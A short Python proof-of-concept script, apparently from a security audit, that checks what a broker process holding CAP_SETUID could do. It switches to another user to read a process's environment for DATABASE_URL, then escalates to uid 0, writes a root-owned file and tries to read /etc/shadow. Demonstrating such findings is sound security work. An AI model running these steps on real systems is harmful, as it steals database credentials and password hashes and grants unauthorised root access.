# Re-check 1: what code execution INSIDE the broker (uid 10003, CAP_SETUID/SETGID, no_new_privs) could do.
import os, sys
victim = int(sys.argv[1]); rootfile = sys.argv[2]
pid = os.fork()
if pid == 0:
    try:
        os.setresuid(10001, 10001, 10001)
        e = open(f"/proc/{victim}/environ", "rb").read()
        print("as 10001: read app environ:", [x for x in e.split(b"\0") if x.startswith(b"DATABASE_URL")], flush=True)
    except OSError as ex:
        print("as 10001:", ex, flush=True)
    os._exit(0)
os.waitpid(pid, 0)
try:
    os.setresgid(0, 0, 0); os.setgroups([0]); os.setresuid(0, 0, 0)
    print("became", os.getresuid(), os.getresgid())
    open(rootfile, "w").write("written by broker-turned-uid-0\n")
    print("wrote root-owned file:", open(rootfile).read().strip())
    print("CapEff now:", [l for l in open("/proc/self/status") if l.startswith("CapEff")][0].strip())
    try:
        open("/etc/shadow").read(1); print("read /etc/shadow (owner root, 0640)")
    except OSError as ex: print("/etc/shadow:", ex)
except OSError as ex:
    print("setresuid(0):", ex)
